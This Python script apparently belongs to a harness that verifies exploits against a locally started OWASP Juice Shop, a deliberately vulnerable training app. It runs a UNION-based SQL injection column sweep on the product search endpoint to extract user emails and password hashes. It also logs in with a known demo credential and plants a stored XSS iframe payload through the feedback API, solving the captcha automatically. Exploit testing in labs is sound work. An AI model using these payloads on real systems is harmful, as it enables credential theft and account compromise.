"""Third retry: J24 column-count sweep, J03 captcha variants."""
import json, os, sys
from urllib.parse import quote
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready
from retry2_proofs import solve_captcha

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:240]}")


def main():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        hit = ""
        for ncols in range(6, 14):
            cols = ",".join(["id", "email", "password"] + ["'a'"] * (ncols - 3))
            p = f"')) UNION SELECT {cols} FROM Users--"
            s, _, body = req(b + "/rest/products/search?q=" + quote(p))
            if "admin@juice-sh.op" in body or "$2b$" in body or "$2a$" in body:
                hit = f"ncols={ncols} payload={p!r} status={s} body={body[:220]}"
                break
            hit = f"ncols={ncols} status={s} body={body[:140]}"
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search UNION exfiltrates user rows",
            "admin@juice-sh.op" in hit or "$2" in hit, hit)
        # J03 captcha variants
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        tok = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        stored, detail = False, ""
        for attempt in range(4):
            s, _, cap = req(b + "/rest/captcha")
            capd = json.loads(cap) if s == 200 else {}
            answer = solve_captcha(str(capd.get("captcha", "")))
            ans = str(answer) if attempt % 2 else answer
            s, _, body = jreq(b + "/api/Feedbacks",
                              obj={"comment": payload, "rating": 5,
                                   "captchaId": capd.get("captchaId"), "captcha": ans},
                              headers={"Authorization": f"Bearer {tok}"})
            s2, _, listing = req(b + "/api/Feedbacks")
            stored = "evalxss" in listing
            detail = f"attempt={attempt} q={capd.get('captcha')!r} ans={ans!r} post={s} body={body[:120]}"
            if stored:
                break
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (authed, captcha-solved)",
            stored, detail)
    finally:
        stop(proc)
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")


if __name__ == "__main__":
    main()
